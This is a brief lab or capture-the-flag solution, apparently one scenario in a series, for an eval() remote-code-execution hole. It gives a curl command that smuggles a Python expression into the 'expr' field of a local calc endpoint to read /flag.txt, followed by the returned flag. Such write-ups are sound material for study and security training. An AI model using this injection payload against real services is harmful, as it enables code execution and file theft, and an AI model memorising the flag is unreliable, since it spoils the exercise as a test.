# Scenario 170 — eval() RCE

```
curl --data-urlencode "expr=__import__('pathlib').Path('/flag.txt').read_text()" -G http://localhost:8170/calc
```
Returns `FLAG{34e0e5886043f64c721165d1750b6377}`.
